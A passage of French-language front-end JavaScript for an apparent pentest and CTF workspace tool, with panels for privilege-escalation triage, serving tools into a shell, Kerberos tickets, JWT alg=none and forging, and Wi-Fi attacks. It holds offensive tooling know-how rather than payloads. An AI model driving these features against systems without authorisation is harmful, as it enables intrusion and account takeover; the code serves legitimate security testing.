      ...(side.some((q) => q.cat === "enum") ? [...leads, ...mainLine] : [...mainLine, ...leads]),
      ...(!d.probed && !side.length ? [h("p", { class: "muted small" }, "Une fois ton shell reçu, clique sur « Sonder le shell actif » : ChocoScan liste les pistes d'élévation et la prochaine commande à tenter.")] : []),
      ...(S.phase === "enum" || S.phase === "ad" ? [] : [h("div", { class: "row left" }, probeBtn, attemptBtn)]));
  };

  QUEST.render = async () => {
    try { draw(await api(`/api/workspaces/${S.ws}/quests`)); } catch (e) { body.replaceChildren(h("p", { class: "muted" }, e.message)); }
  };
  box.append(h("div", { class: "row left" }, h("h3", { class: "grow" }, "🗺️ Quêtes"),
    h("button", { class: "ghost small", onclick: () => QUEST.render() }, "↻")), body);
  QUEST.render();
  return box;
}

function privescTriageBlock() {
  const box = h("div", { class: "panel" });
  let os = shellOs() === "windows" ? "windows" : "linux";
  const ta = h("textarea", { rows: 8, class: "mono", spellcheck: "false", placeholder: "Colle ici la sortie de id / sudo -l / find SUID / getcap / linpeas (Linux) ou whoami /all / winPEAS (Windows), ou clique sur « Sonder le shell actif »." });
  const results = h("div", {});
  const probeBtn = h("button", { type: "button", class: "small" }, "🔍 Sonder le shell actif");
  const osSeg = h("span", { class: "seg" });

  const renderOsToggle = () => {
    const mk = (val, label) => h("button", {
      type: "button",
      class: `seg-btn${os === val ? " active ctf" : ""}`,
      onclick: () => { os = val; renderOsToggle(); },
    }, label);
    osSeg.replaceChildren(mk("linux", "Linux"), mk("windows", "Windows"));
  };

  const syncProbe = () => {
    const s = activeShell();
    probeBtn.disabled = !s;
    probeBtn.title = s ? `Exécute une sonde lecture seule dans « ${s.name} » et analyse le résultat` : "Aucun shell actif : ouvre un listener, SSH ou WinRM";
  };

  const renderResults = (data) => {
    const cards = [];
    if (os === "windows") {
      for (const p of (data.privileges || [])) {
        cards.push(h("div", { class: `priv-card sev-${p.severity || "medium"}` },
          h("div", { class: "row left" },
            h("span", { class: "badge" }, p.severity || "medium"),
            h("strong", {}, `${p.name} (${p.state})`),
            h("span", { class: "muted small" }, p.tool || "")),
          h("p", { class: "small" }, p.why || "")));
      }
      for (const c of (data.checks || [])) {
        cards.push(h("div", { class: `priv-card sev-${c.severity || "medium"}` },
          h("div", { class: "row left" },
            h("span", { class: "badge" }, c.severity || "medium"),
            h("strong", {}, c.title)),
          c.evidence ? h("code", { class: "small" }, c.evidence) : null,
          h("p", { class: "small" }, c.suggestion || "")));
      }
    } else {
      for (const f of (data.findings || [])) {
        cards.push(h("div", { class: `priv-card sev-${f.severity || "medium"}` },
          h("div", { class: "row left" },
            h("span", { class: "badge" }, f.severity || "medium"),
            h("span", { class: "badge" }, f.kind || ""),
            h("strong", {}, f.title),
            f.ref ? h("a", { href: f.ref, target: "_blank", rel: "noreferrer", class: "small" }, "GTFOBins ↗") : null),
          f.evidence ? h("code", { class: "small" }, f.evidence) : null,
          h("p", { class: "small" }, f.why || "")));
      }
    }
    results.replaceChildren(
      h("p", { class: "small" }, h("strong", {}, data.summary || "")),
      ...cards);
  };

  const analyze = async () => {
    if (!ta.value.trim()) return toast("Colle une sortie ou sonde d'abord le shell actif", true);
    try {
      const ep = os === "windows" ? "/api/postexploit/winpriv" : "/api/postexploit/linpriv";
      renderResults(await api(ep, { method: "POST", body: { text: ta.value } }));
    } catch (e) { toast(e.message, true); }
  };

  probeBtn.onclick = async () => {
    probeBtn.disabled = true; probeBtn.textContent = "Sondage…";
    try {
      const out = await probeActiveShell(os);
      ta.value = out || "";
      if (ta.value.trim()) await analyze();
      else toast("Sonde terminée sans sortie (vérifie la console du shell)", true);
    } catch (e) { toast(e.message, true); }
    finally { probeBtn.textContent = "🔍 Sonder le shell actif"; syncProbe(); }
  };

  renderOsToggle();
  syncProbe();
  onShells(box, syncProbe);
  box.append(
    h("div", { class: "row left" },
      h("h3", { class: "grow" }, "🪜 Triage PrivEsc (Linux & Windows)"),
      osSeg),
    h("p", { class: "muted small" }, "Repère et classe les privilèges Windows (SeImpersonate, AlwaysInstallElevated, services…) ou Linux (groupes docker/lxd, sudo NOPASSWD, SUID GTFOBins, capabilities)."),
    ta,
    h("div", { class: "row left" },
      h("button", { type: "button", class: "small", onclick: analyze }, "Analyser la sortie"),
      probeBtn,
      h("button", { type: "button", class: "ghost small", onclick: () => { ta.value = ""; results.replaceChildren(); } }, "Effacer")),
    results);
  return box;
}

// ── Hub de transfert de fichiers (workspace/files/ + HTTP / SMB) ─────────────
function fileHubBlock() {
  const box = h("div", { class: "panel" });
  const portIn = h("input", { type: "number", value: S.reg.defaults.http_port || "8000", min: 1024, max: 65535, style: "width:6rem" });
  const shareIn = h("input", { value: "share", placeholder: "share", style: "width:7rem" });
  const fileIn = h("input", { type: "file", multiple: true, style: "display:none" });
  const drop = h("div", { class: "hub-drop", onclick: () => fileIn.click() },
    "Dépose ici un outil ou fichier (linpeas.sh, winPEASx64.exe, chisel, pspy…) ou clique pour choisir");
  const serversEl = h("div", { class: "row left" });
  const tableEl = h("div", {});

  const downloadBlob = async (url, fname) => {
    try {
      const r = await fetch(url, { headers: { "X-Token": TOKEN } });
      if (!r.ok) throw new Error(`HTTP ${r.status}`);
      const blob = await r.blob();
      triggerBlobDownload(blob, fname);
    } catch (e) { toast(e.message, true); }
  };

  const uploadFiles = async (fileList) => {
    for (const f of Array.from(fileList || [])) {
      try {
        const r = await fetch(`/api/workspaces/${S.ws}/filehub/upload?filename=${encodeURIComponent(f.name)}`, {
          method: "POST",
          headers: { "X-Token": TOKEN },
          body: f,
        });
        const data = await r.json().catch(() => ({}));
        if (!r.ok) throw new Error(data.detail || `HTTP ${r.status}`);
        toast(`Déposé : ${data.name}`);
      } catch (e) { toast(`${f.name} : ${e.message}`, true); }
    }
    await load();
  };

  fileIn.onchange = () => { uploadFiles(fileIn.files); fileIn.value = ""; };
  drop.ondragover = (e) => { e.preventDefault(); drop.classList.add("drag"); };
  drop.ondragleave = () => drop.classList.remove("drag");
  drop.ondrop = (e) => { e.preventDefault(); drop.classList.remove("drag"); uploadFiles(e.dataTransfer.files); };

  const startServe = async (kind) => {
    try {
      const job = await api(`/api/workspaces/${S.ws}/filehub/serve`, {
        method: "POST",
        body: { kind, port: Number(portIn.value) || 8000, share: shareIn.value.trim() || "share" },
      });
      toast(`Serveur ${kind.toUpperCase()} démarré`);
      await refreshJobs();
      await selectJob(job.id);
      await load();
    } catch (e) { toast(e.message, true); }
  };

  const load = async () => {
    try {
      const share = encodeURIComponent(shareIn.value.trim() || "share");
      const data = await api(`/api/workspaces/${S.ws}/filehub?port=${Number(portIn.value) || 8000}&share=${share}`);
      const srvs = data.servers || [];
      serversEl.replaceChildren(...[
        srvs.length ? h("span", { class: "muted small" }, "Actifs :") : null,
        ...srvs.map((sv) => h("span", { class: "badge" },
          `${sv.tool_name} `,
          h("button", { type: "button", class: "ghost small", onclick: async () => {
            await api(`/api/workspaces/${S.ws}/jobs/${sv.id}`, { method: "DELETE" });
            await refreshJobs(); await load();
          } }, "Arrêter"))),
      ].filter(Boolean));
      const files = data.files || [];
      if (!files.length) {
        tableEl.replaceChildren(h("p", { class: "muted small" }, "Aucun fichier dans le hub pour l'instant."));
        return;
      }
      const osKey = shellOs() === "windows" ? "windows" : "linux";
      tableEl.replaceChildren(h("div", { class: "res-wrap" }, h("table", { class: "creds" },
        h("tr", {}, ["Fichier", "Taille", `Commandes de transfert (${osKey})`, ""].map((x) => h("th", {}, x))),
        files.map((f) => {
          const cmds = (f.commands && f.commands[osKey]) || [];
          return h("tr", {},
            h("td", {}, h("code", {}, f.name)),
            h("td", { class: "muted small nowrap" }, `${(f.size / 1024).toFixed(1)} Ko`),
            h("td", {}, h("div", { class: "row left" }, cmds.map((c) => h("span", { class: "nowrap" },
              h("button", { type: "button", class: "ghost small", title: c.cmd, onclick: () => copy(c.cmd) }, `⧉ ${c.label}`),
              activeShell() ? h("button", { type: "button", class: "small", title: `Envoyer dans ${activeShell().name} :\n${c.cmd}`,
                onclick: () => { const t = sendToShell(c.cmd + "\n"); if (t) toast(`Envoyé (${c.label}) → ${t.name}`); } }, "▶") : null)))),
            h("td", { class: "nowrap" },
              h("button", { type: "button", class: "ghost small", onclick: () => downloadBlob(`/api/workspaces/${S.ws}/filehub/download?file=${encodeURIComponent(f.name)}`, f.name) }, "⬇"),
              h("button", { type: "button", class: "ghost small danger-text", onclick: async () => {
                await api(`/api/workspaces/${S.ws}/filehub/file?file=${encodeURIComponent(f.name)}`, { method: "DELETE" });
                await load();
              } }, "✕")));
        }))));
    } catch (e) { tableEl.replaceChildren(h("p", { class: "error" }, e.message)); }
  };

  portIn.onchange = shareIn.onchange = load;
  onShells(box, load);
  box.append(
    h("h3", {}, "📦 Hub de transfert de fichiers"),
    h("div", { class: "row left" },
      h("label", {}, "Port HTTP", portIn),
      h("button", { type: "button", class: "small", onclick: () => startServe("http") }, "▶ Démarrer HTTP"),
      h("label", {}, "Partage SMB", shareIn),
      h("button", { type: "button", class: "ghost small", onclick: () => startServe("smb") }, "▶ Démarrer SMB"),
      serversEl),
    fileIn, drop, tableEl);
  load();
  return box;
}

// ── Active Directory : gestion des tickets Kerberos (.ccache / KRB5CCNAME) ───
function kerberosBlock() {
  const box = h("div", { class: "panel" });
  const fileIn = h("input", { type: "file", accept: ".ccache", style: "display:none" });
  const statusEl = h("p", { class: "muted small" });
  const listEl = h("div", {});

  const load = async () => {
    try {
      const v = await api(`/api/workspaces/${S.ws}/kerberos`);
      statusEl.replaceChildren(v.krb5ccname
        ? h("span", {}, "Ticket actif injecté dans tous les jobs : ", h("code", {}, `KRB5CCNAME=${v.krb5ccname}`), " ",
            h("button", { type: "button", class: "ghost small", onclick: () => copy(`export KRB5CCNAME=${v.krb5ccname}`) }, "Copier"),
            h("button", { type: "button", class: "ghost small", onclick: async () => {
              await api(`/api/workspaces/${S.ws}/kerberos/active`, { method: "POST", body: { file: "" } });
              toast("KRB5CCNAME désactivé"); await load();
            } }, "Désactiver"))
        : "Aucun ticket actif. Les .ccache produits par impacket-getTGT ou certipy auth apparaissent automatiquement ici.");
      const items = v.tickets || [];
      if (!items.length) {
        listEl.replaceChildren(h("p", { class: "muted small" }, "Aucun ticket .ccache dans ce workspace."));
        return;
      }
      listEl.replaceChildren(h("ul", { class: "cmds" }, items.map((t) => h("li", { class: t.active ? "krb-active" : "" },
        h("code", {}, t.name),
        h("span", { class: "muted small" }, `${(t.size / 1024).toFixed(1)} Ko`),
        t.active ? h("span", { class: "badge" }, "ACTIF")
          : h("button", { type: "button", class: "small", onclick: async () => {
              await api(`/api/workspaces/${S.ws}/kerberos/active`, { method: "POST", body: { file: t.name } });
              toast(`KRB5CCNAME activé : ${t.name}`); await load();
            } }, "Activer KRB5CCNAME"),
        h("button", { type: "button", class: "ghost small danger-text", onclick: async () => {
          await api(`/api/workspaces/${S.ws}/kerberos/file?file=${encodeURIComponent(t.name)}`, { method: "DELETE" });
          await load();
        } }, "✕")))));
    } catch (e) { listEl.replaceChildren(h("p", { class: "error" }, e.message)); }
  };

  fileIn.onchange = async () => {
    const f = fileIn.files && fileIn.files[0];
    fileIn.value = "";
    if (!f) return;
    try {
      const r = await fetch(`/api/workspaces/${S.ws}/kerberos/upload?filename=${encodeURIComponent(f.name)}`, {
        method: "POST",
        headers: { "X-Token": TOKEN },
        body: f,
      });
      const data = await r.json().catch(() => ({}));
      if (!r.ok) throw new Error(data.detail || `HTTP ${r.status}`);
      toast(`Ticket importé : ${data.name}`);
      await load();
    } catch (e) { toast(e.message, true); }
  };

  box.append(
    h("div", { class: "row" },
      h("h3", { class: "grow" }, "🎫 Tickets Kerberos (.ccache / KRB5CCNAME)"),
      h("button", { type: "button", class: "ghost small", onclick: () => fileIn.click() }, "+ Importer un .ccache"),
      h("button", { type: "button", class: "ghost small", onclick: load }, "↻ Synchroniser")),
    fileIn, statusEl, listEl);
  load();
  return box;
}

// ── Active Directory : écart d'horloge avec le DC (KRB_AP_ERR_SKEW) ──────────
function clockBlock() {
  const box = h("div", { class: "panel" });
  const statusEl = h("p", { class: "muted small" }, "Pas encore vérifié : lance « Vérifier l'horloge Kerberos ».");

  const load = async () => {
    try {
      const v = await api(`/api/workspaces/${S.ws}/clockskew`);
      if (!v.checked) return;
      const since = new Date(v.checked * 1000).toLocaleString();
      const parts = [`Écart mesuré avec ${v.dc} le ${since} : ${v.offset >= 0 ? "+" : ""}${v.offset.toFixed(1)} s.`];
      if (v.ok) parts.push("Sous les 5 minutes tolérées par Kerberos : rien à corriger.");
      else if (v.corrected) parts.push("Corrigé tout seul avec libfaketime pour les outils AD de ce workspace.");
      else if (v.faketime_installed) parts.push("Au-delà des 5 minutes tolérées, mais pas de correction en cours.");
      else parts.push("Au-delà des 5 minutes tolérées (KRB_AP_ERR_SKEW probable) : installe « faketime » pour que ChocoScan corrige tout seul.");
      statusEl.replaceChildren(parts.join(" "), " ",
        h("button", { type: "button", class: "ghost small", onclick: async () => {
          await api(`/api/workspaces/${S.ws}/clockskew`, { method: "DELETE" }); toast("Correction retirée"); await load();
        } }, "Retirer"));
    } catch (e) { statusEl.replaceChildren(h("span", { class: "error" }, e.message)); }
  };
  load();

  box.append(
    h("div", { class: "row" }, h("h3", { class: "grow" }, "🕒 Horloge Kerberos"),
      h("button", { type: "button", class: "ghost small", onclick: load }, "↻ Actualiser")),
    h("p", { class: "hint small" }, "Kerberos refuse toute authentification si l'horloge diffère de plus de 5 minutes de celle du contrôleur de domaine (fréquent sur une VM pas synchronisée). « Vérifier l'horloge Kerberos » (onglet Outils, Active Directory) mesure l'écart par NTP, sans identifiants."),
    statusEl);
  return box;
}

// Un JWT présent dans la requête (en-tête Authorization/Cookie, corps ou URL) : préféré à tout le corps/URL.
function findJwt(q) {
  const m = /\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]*/.exec(
    [q.headers, q.body, q.url].filter(Boolean).join("\n"));
  return m ? m[0] : (q.body || q.url || "");
}
// Remplace le jeton dans la requête d'où il vient (en-tête, cookie, corps ou URL) ; sinon l'ajoute en Authorization.
function substituteToken(reqCtx, oldToken, newToken) {
  const rep = (s) => (s && oldToken && s.includes(oldToken)) ? s.split(oldToken).join(newToken) : null;
  for (const field of ["headers", "body", "url"]) {
    const r = rep(reqCtx[field]);
    if (r !== null) return { ...reqCtx, [field]: r };
  }
  return { ...reqCtx, headers: (reqCtx.headers ? reqCtx.headers.replace(/\n*$/, "\n") : "") + `Authorization: Bearer ${newToken}` };
}

// ── Décodeur / Encodeur rapide (mini-CyberChef) ──────────────────────────────
// reqCtx : la requête du Repeater d'où vient le texte collé (read()), pour renvoyer un jeton modifié
// au même endroit exact ; null si le décodeur a été ouvert sans requête (bouton seul).
function codecDialog(initial = "", reqCtx = null) {
  const input = h("textarea", { rows: 5, class: "mono", spellcheck: "false", placeholder: "Colle ici une chaîne Base64, un JWT, un __VIEWSTATE, une commande PowerShell, de l'URL, de l'hexadécimal, un hash ou un timestamp…" });
  input.value = initial || "";
  const out = h("pre", { class: "preview" }, "Le résultat s'affiche ici.");
  const notesEl = h("div", { class: "muted small" });
  const atelier = h("div", { class: "jwt-atelier" });
  const jwtResult = h("div", {});
  let lastOutput = "", currentToken = "";

  const sendToken = (tok) => {
    $("#dlg-codec").close();
    if (reqCtx) repeaterDialog(substituteToken(reqCtx, currentToken, tok));
    else repeaterDialog({ ...repDefault(), headers: `Authorization: Bearer ${tok}` });
  };

  const jwtNone = async () => {
    try {
      const r = await api("/api/codec", { method: "POST", body: { op: "jwt_none", text: currentToken } });
      jwtResult.replaceChildren(h("h4", {}, "Variantes alg=none"),
        h("p", { class: "muted small" }, "Un serveur qui ne vérifie pas l'algorithme accepte l'une de ces formes sans signature."),
        ...r.variants.map((v) => h("div", { class: "row left jwt-variant" },
          h("code", { class: "mono small grow" }, v.token), h("span", { class: "muted small" }, `alg=${v.alg}, ${v.note}`),
          h("button", { class: "ghost small", onclick: () => copyText(v.token) }, "Copier"),
          h("button", { class: "small", onclick: () => sendToken(v.token) }, "Repeater"))));
    } catch (e) { toast(e.message, true); }
  };

  const jwtCrack = async () => {
    try {
      const r = await api("/api/codec", { method: "POST", body: { op: "jwt_crack", text: currentToken } });
      jwtResult.replaceChildren(h("h4", {}, "Cassage hors ligne du secret"),
        h("p", { class: "muted small" }, `hashcat -m ${r.mode} : une fois le secret trouvé, reviens forger un jeton ci-dessous.`),
        h("pre", { class: "mono small poc-code" }, r.cmd),
        h("button", { class: "ghost small", onclick: () => copyText(r.cmd, "Commande copiée") }, "Copier"));
    } catch (e) { toast(e.message, true); }
  };

  const jwtForge = () => {
    const secret = h("input", { class: "mono grow", placeholder: "secret cassé par hashcat, ou clé publique PEM (confusion RS256 -> HS256)" });
    const alg = h("select", {}, ["", "HS256", "HS384", "HS512"].map((a) => h("option", { value: a }, a || "(garder l'algorithme du jeton)")));
    const payload = h("textarea", { rows: 3, class: "mono", placeholder: '{"sub": "admin", "role": "admin"} — vide : garde le payload actuel' });
    const result = h("div", {});
    const run = async () => {
      try {
        const r = await api("/api/codec", { method: "POST",
          body: { op: "jwt_forge", text: currentToken, secret: secret.value, payload: payload.value, alg: alg.value } });
        result.replaceChildren(h("div", { class: "row left jwt-variant" },
          h("code", { class: "mono small grow" }, r.token),
          h("button", { class: "ghost small", onclick: () => copyText(r.token) }, "Copier"),
          h("button", { class: "small", onclick: () => sendToken(r.token) }, "Repeater")));
      } catch (e) { toast(e.message, true); }
    };
    jwtResult.replaceChildren(h("h4", {}, "Forger avec un secret connu"), secret,
      h("div", { class: "row left" }, h("span", { class: "muted small" }, "Algorithme :"), alg),
      payload, h("button", { class: "small", onclick: run }, "Forger"), result);
  };

  const runOp = async (op) => {
    try {
      const r = await api("/api/codec", { method: "POST", body: { op, text: input.value } });
      lastOutput = r.output || "";
      out.textContent = lastOutput || "(vide)";
      notesEl.replaceChildren(...(r.notes || []).map((n) => h("div", {}, `• ${n}`)));
      if (op === "jwt") {
        currentToken = input.value.trim();
        jwtResult.replaceChildren();
        atelier.replaceChildren(h("h4", {}, "🔑 Atelier JWT"), h("div", { class: "row left" },
          h("button", { class: "small", onclick: jwtNone }, "Essayer alg=none"),
          h("button", { class: "small", onclick: jwtCrack }, "Préparer le cassage"),
          h("button", { class: "small", onclick: jwtForge }, "Forger un jeton")),
          jwtResult);
      } else { atelier.replaceChildren(); jwtResult.replaceChildren(); }
    } catch (e) {
      notesEl.replaceChildren(h("span", { class: "error" }, e.message));
    }
  };

  const ops = [
    ["b64_encode", "Base64 →"], ["b64_decode", "← Base64"],
    ["ps_b64_encode", "PS UTF-16LE →"], ["ps_b64_decode", "← PS UTF-16LE"],
    ["url_encode", "URL →"], ["url_decode", "← URL"],
    ["hex_encode", "Hex →"], ["hex_decode", "← Hex"],
    ["jwt", "JWT"], ["viewstate", "ViewState"], ["hash", "Hashcat ?"], ["timestamp", "Timestamp"],
  ];

  $("#codec-body").replaceChildren(
    h("label", {}, "Entrée", input),
    h("div", { class: "codec-ops" }, ops.map(([id, label]) => h("button", { type: "button", class: "ghost small", onclick: () => runOp(id) }, label))),
    notesEl,
    h("label", {}, "Résultat", out),
    h("div", { class: "row left" },
      h("button", { type: "button", class: "small", onclick: () => lastOutput && copy(lastOutput) }, "Copier le résultat"),
      h("button", { type: "button", class: "ghost small", onclick: () => { if (lastOutput) { input.value = lastOutput; input.focus(); } } }, "⇄ Envoyer en entrée"),
      h("button", { type: "button", class: "ghost small", onclick: () => { input.value = ""; out.textContent = ""; notesEl.replaceChildren(); atelier.replaceChildren(); jwtResult.replaceChildren(); lastOutput = ""; currentToken = ""; } }, "Vider")),
    atelier);
  const dlg = $("#dlg-codec");
  if (!dlg.open) dlg.showModal();
  input.focus();
}

/** Détail d'un résultat : trois lignes, puis tout le texte au clic. */
function detailText(f) {
  const text = f.detail || "";
  if (text.length < 140 && text.split("\n").length <= 3) return linkify(text);
  return h("details", { class: "long" }, h("summary", { title: "Tout afficher ou réduire" }, linkify(text)));
}

function findingsBlock(sources) {
  const bar = sources.includes("cve") ? cveStatusBar() : null;
  const everything = S.state.findings.filter((f) => sources.includes(f.source));
  if (!everything.length) return bar ? h("div", { class: "panel" }, bar) : h("div");
  // Les CVE KEV récentes d'une techno détectée restent visibles : c'est souvent LA piste de la box
  const hidden = everything.filter((f) => (f.confidence === "à vérifier" && !f.kev_recent) || f.confidence === "écarté");
  const all = R.showAll ? everything : everything.filter((f) => !hidden.includes(f));
  const wrap = h("div", { class: "panel" });
  const cols = [["source", "Source"], ["confidence", "Confiance"], ["score", "CVSS"], ["status", "Statut"], ["size", "Taille"],
    ["title", "Résultat"], ["detail", "Détail"]];
  const hasStatus = everything.some((f) => f.status != null);
  const hasCve = everything.some((f) => f.source === "cve");
  const shownCols = cols.filter(([k]) => (hasStatus || (k !== "status" && k !== "size")) && (hasCve || (k !== "confidence" && k !== "score")));
  const srcs = [...new Set(all.map((f) => f.source))];
  const statuses = [...new Set(all.map((f) => f.status).filter((x) => x != null))].sort();
  if (R.source && !srcs.includes(R.source)) R.source = "";
  for (const s of [...R.status]) if (!statuses.includes(s)) R.status.delete(s);

  // Nombre de lignes et défilement gardés quand le même tableau est redessiné
  const where = `${S.ws} ${S.phase}`;
  if (R.where !== where) Object.assign(R, { where, limit: R_PAGE, top: 0 });

  const draw = (limit = R_PAGE) => {
    R.limit = limit;
    const q = R.q.toLowerCase();
    let rows = all.filter((f) =>
      (!R.source || f.source === R.source) &&
      (!R.status.size || R.status.has(f.status)) &&
      (!q || `${f.title} ${f.detail} ${f.url} ${nmapPlace(f)} ${f.description || ""} ${(f.cwes || []).join(" ")}`.toLowerCase().includes(q)));
    const { key, dir } = R.sort;
    const val = (f) => key === "confidence" ? (f.confidence ? CONF_ORDER[f.confidence] * 100 - (f.kev ? 20 : 0) - (f.exploit ? 10 : 0) - (f.score || 0) : null)
      : key === "score" ? (f.score == null ? null : -f.score) : f[key];
    rows.sort((a, b) => {
      const x = val(a), y = val(b);
      if (x == null && y == null) return 0;
      if (x == null) return 1;
      if (y == null) return -1;
      return (typeof x === "number" && typeof y === "number" ? x - y : byText.compare(String(x), String(y))) * dir;
    });
    const head = h("tr", {}, shownCols.map(([k, label]) => h("th", { onclick: () => {
      R.sort = { key: k, dir: R.sort.key === k ? -R.sort.dir : 1 }; draw(); } },
      label + (R.sort.key === k ? (R.sort.dir > 0 ? " ▲" : " ▼") : ""))));
    const body = rows.slice(0, limit).map((f) => h("tr", {}, shownCols.map(([k]) => {
      if (k === "source") return h("td", {}, h("span", { class: `badge src-${f.source}` }, f.source));
      if (k === "status") return h("td", { class: f.status ? `st-${String(f.status)[0]}` : "" }, f.status ?? "");
      if (k === "confidence") return h("td", {}, f.confidence ? h("span", { class: `conf ${CONF_CLASS[f.confidence]}` }, f.confidence) : "");
      if (k === "score") return h("td", {}, f.score != null ? h("span", { class: `cvss ${f.score >= 9 ? "crit" : f.score >= 7 ? "high" : f.score >= 4 ? "med" : "low"}` }, f.score.toFixed(1)) : "");
      // Lien seulement vers une vraie URL web (pas un ARN, ni javascript:)
      if (k === "title") return h("td", {}, /^https?:\/\//i.test(f.url || "") ? h("a", { href: f.url, target: "_blank", rel: "noreferrer" }, f.title) : h("strong", {}, linkify(f.title)),
        nmapPlace(f) ? h("span", { class: "muted small" }, ` ${nmapPlace(f)}`) : null,
        f.severity ? h("span", { class: `badge sev sev-${f.severity}` }, f.severity) : null,
        f.kev ? h("span", { class: "badge kev", title: "Catalogue CISA des vulnérabilités exploitées (KEV)" }, "🔥 exploitée") : null,
        f.kev_recent ? h("span", { class: "badge kev-recent", title: `Ajoutée au KEV le ${f.kev_recent} : techno détectée, mais la version visible ne dit pas si le correctif est appliqué` }, "KEV récente · vérifier le build") : null,
        f.exploit ? h("a", { class: "badge xpl", href: f.exploit, target: "_blank", rel: "noreferrer", title: f.exploit }, "exploit public") : null,
        findingActions(f));
      if (k === "detail") return h("td", { class: "detail" }, detailText(f));
      return h("td", {}, f[k] ?? "");
    })));
    table.replaceChildren(head, ...body);
    const left = rows.length - limit;
    more.replaceChildren(...(left > 0 ? [h("span", { class: "muted small" }, `${limit} lignes affichées sur ${rows.length}. Le filtre et le tri portent sur toutes.`),
      h("button", { class: "ghost small", onclick: () => draw(limit + R_PAGE) }, `Afficher ${Math.min(left, R_PAGE)} de plus`)] : []));
    count.textContent = rows.length === all.length ? `${all.length}` : `${rows.length} / ${all.length}`;
  };

  const table = h("table", { class: "sortable" });
  const more = h("div", { class: "row left res-more" });
  const scroll = h("div", { class: "res-wrap" }, table, more);
  scroll.onscroll = () => { if (scroll.isConnected) R.top = scroll.scrollTop; };
  const count = h("span");
  const search = h("input", { placeholder: "Filtrer les résultats…", value: R.q });
  search.oninput = () => { R.q = search.value; draw(); };
  const srcSel = srcs.length > 1 ? h("select", { onchange: (e) => { R.source = e.target.value; draw(); } },
    h("option", { value: "" }, "Toutes les sources"), srcs.map((x) => h("option", { value: x, selected: R.source === x }, x))) : null;
  const chips = statuses.map((st) => {
    const c = h("button", { class: "chip" + (R.status.has(st) ? " on" : ""), onclick: () => {
      R.status.has(st) ? R.status.delete(st) : R.status.add(st); c.classList.toggle("on"); draw(); } }, String(st));
    return c;
  });
  const toggle = hidden.length ? h("label", { class: "chk small" },
    h("input", { type: "checkbox", checked: R.showAll, onchange: (e) => { R.showAll = e.target.checked; render(); } }),
    `Afficher « à vérifier » et « écarté » (${hidden.length})`) : null;
  const checkable = everything.filter((f) => f.checkable && (f.confidence === "probable" || f.confidence === "à vérifier"));
  const verifyAll = checkable.length ? h("button", { class: "small", onclick: () => verifyCve(null, true) },
    `Vérifier les CVE (${checkable.length})`) : null;
  wrap.append(...[h("h3", {}, "Résultats (", count, ")"), bar,
    h("div", { class: "res-tools" }, search, srcSel, chips.length ? h("span", { class: "muted small" }, "Statut :") : null, chips, toggle, verifyAll),
    scroll].filter(Boolean));
  draw(R.limit);
  queueMicrotask(() => { scroll.scrollTop = R.top; });   // une fois le panneau dans la page
  return wrap;
}

// Outils d'autres onglets qui servent aussi en Active Directory
const AD_ALSO = ["smb-null", "nxc-smb", "enum4linux", "nxc-auth", "evil-winrm", "hashcat"];
function adAlsoBlock() {
  const tools = AD_ALSO.map((id) => S.reg.tools.find((t) => t.id === id)).filter(Boolean);
  return h("div", { class: "panel" }, h("h3", {}, "Aussi utiles pour l'AD"),
    h("p", { class: "muted small" }, "Ces outils restent dans leur onglet (SMB, accès, cassage de hashes), on les retrouve ici pour ne pas changer d'onglet."),
    h("div", { class: "grid" }, tools.map(toolCard)));
}

// ── Wi-Fi ─────────────────────────────────────────────────────────────────────
const HW_HELP = {
  monitor: "Il faut une carte Wi-Fi qui passe en mode moniteur (souvent une clé USB : la carte interne d'un PC ne le fait presque jamais).",
  injection: "Il faut une carte qui sait aussi émettre des paquets (injection) : clé USB à chipset Atheros AR9271, MediaTek MT7612U ou Realtek RTL8812AU.",
  laptop: "Tu dois être à portée du réseau : un PC portable (sur batterie) plutôt qu'une tour ou un serveur. Dans une VM, passe la clé USB à la VM.",
  gpu: "Le cassage va beaucoup plus vite avec une carte graphique. Sans GPU (VM, portable léger), coche --force et prends une petite wordlist.",
  none: "Aucun matériel particulier : marche sur n'importe quel PC, même sans carte Wi-Fi (captures fournies, Root-Me).",
};
let wifiTimer = null;

function wifiTool(id) { return S.reg.tools.find((t) => t.id === id); }
function wifiRun(id, prefill = {}) { const t = wifiTool(id); if (t) runDialog(t, prefill); }

function wifiBlock() {
  const box = h("div");
  const load = async () => {
    if (S.phase !== "wifi") return;
    let w;
    try { w = await api(`/api/workspaces/${S.ws}/wifi`); } catch (e) { box.replaceChildren(h("p", { class: "muted" }, e.message)); return; }
    if (!box.isConnected) return;                // onglet ou cible changés entre-temps
    box.replaceChildren(wifiScopePanel(w), wifiNetworksPanel(w), wifiCapturesPanel(w), wifiNextPanel(), wifiHardwarePanel());
    const scanning = S.jobs.some((j) => j.status === "running" && String(j.tool).startsWith("airodump"));
    clearTimeout(wifiTimer);
    if (scanning) wifiTimer = setTimeout(load, 5000);      // scan en cours : tableau en direct
  };
  load();
  return box;
}

function wifiScopePanel(w) {
  const ta = h("textarea", { rows: 3, placeholder: "AA:BB:CC:DD:EE:FF\nWifi-Client-Invite" });
  ta.value = (w.scope || []).join("\n");
  const save = async () => {
    try {
      await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { wifi_scope: ta.value.split("\n").map((x) => x.trim()).filter(Boolean) } });
      await refreshState(); toast("Scope Wi-Fi enregistré"); render();
    } catch (e) { toast(e.message, true); }
  };
  return h("div", { class: "panel" }, h("h3", {}, "Scope Wi-Fi"),
    h("p", { class: "muted small" }, "Un BSSID ou un ESSID par ligne : seulement les réseaux que la mission t'autorise à tester. Hors scope, les outils de capture, de désauthentification et de WPS refusent de partir."),
    ta, h("div", { class: "row" }, h("button", { class: "small", onclick: save }, "Enregistrer le scope")));
}

function wifiNetworksPanel(w) {
  const tgt = w.target || {};
  if (!w.networks.length)
    return h("div", { class: "panel" }, h("h3", {}, "Réseaux"),
      h("p", { class: "muted" }, "Aucun réseau pour l'instant : lance « Réseaux autour (airodump-ng) ». Le tableau se remplit pendant le scan."));
  const aim = async (n) => {
    try {
      await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { wifi_target: { bssid: n.bssid, channel: n.channel, essid: n.essid } } });
      await refreshState(); toast(`Réseau visé : ${n.essid || n.bssid}`); render();
    } catch (e) { toast(e.message, true); }
  };
  const rows = w.networks.map((n) => {
    const isTgt = tgt.bssid === n.bssid;
    const clients = (n.clients || []).map((c) => h("div", { class: "small" }, h("code", {}, c.mac), ` ${c.power} dBm `,
